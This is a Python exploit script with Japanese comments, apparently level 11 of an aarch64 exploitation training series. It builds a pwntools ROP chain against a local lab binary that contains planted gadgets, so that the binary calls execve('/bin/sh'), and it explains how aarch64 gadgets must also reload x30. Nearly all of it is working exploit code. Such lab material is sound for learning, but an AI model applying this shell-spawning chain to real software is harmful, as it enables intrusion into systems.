"""ROP チェーンを繋いで execve を組み立てる（Lv11）。"""

from .common import *  # noqa: F401,F403

from . import marker as stage_marker

def run_level11() -> bool:
    """ROP チェーンで execve("/bin/sh", argv, NULL) を組み立てる。

    aarch64 の ret は x30 を見るので、各ガジェットは「設定するレジスタ」と
    「次に飛ぶ先（x30）」の 2 ワードをスタックから取る。x86 の pop rdi ; ret を
    並べる感覚だと、x30 を更新し忘れて1個目で止まる。

      gadget_set_x0  (ldp x0, x30, [sp], #16 ; ret)
      gadget_set_x1  (ldp x1, x30, [sp], #16 ; ret)
      gadget_set_x2  (ldp x2, x30, [sp], #16 ; ret)
      gadget_set_x8  (ldp x8, x30, [sp], #16 ; ret)
      gadget_syscall (svc #0 ; ret)
    """
    elf = ELF("./hello_aarch64", checksec=False)
    gx0, gx1, gx2, gx8, gsvc = (elf.symbols[n] for n in
                                ("gadget_set_x0", "gadget_set_x1", "gadget_set_x2",
                                 "gadget_set_x8", "gadget_syscall"))

    chain = (b"A" * OFFSET
             + p64(gx0) + p64(elf.symbols["binsh"])      # x0 = "/bin/sh"
             + p64(gx1) + p64(elf.symbols["argv_lv11"])   # x1 = argv
             + p64(gx2) + p64(0)                         # x2 = NULL
             + p64(gx8) + p64(221)                       # x8 = __NR_execve
             + p64(gsvc))                                # svc #0
    if not clean(chain):
        log.failure("チェーンに空白バイトが混ざっている（scanf で切れる）")
        return False
    log.info(f"chain = {len(chain)} バイト / ガジェット {gx0:#x} {gx1:#x} {gx2:#x} {gx8:#x} {gsvc:#x}")

    io = process("./hello_aarch64")
    io.sendline(chain)
    io.shutdown("send")
    out = io.recvall(timeout=5).decode(errors="replace")
    print(out[-200:])
    return stage_marker(11) in out


def run() -> bool:
    return run_level11()
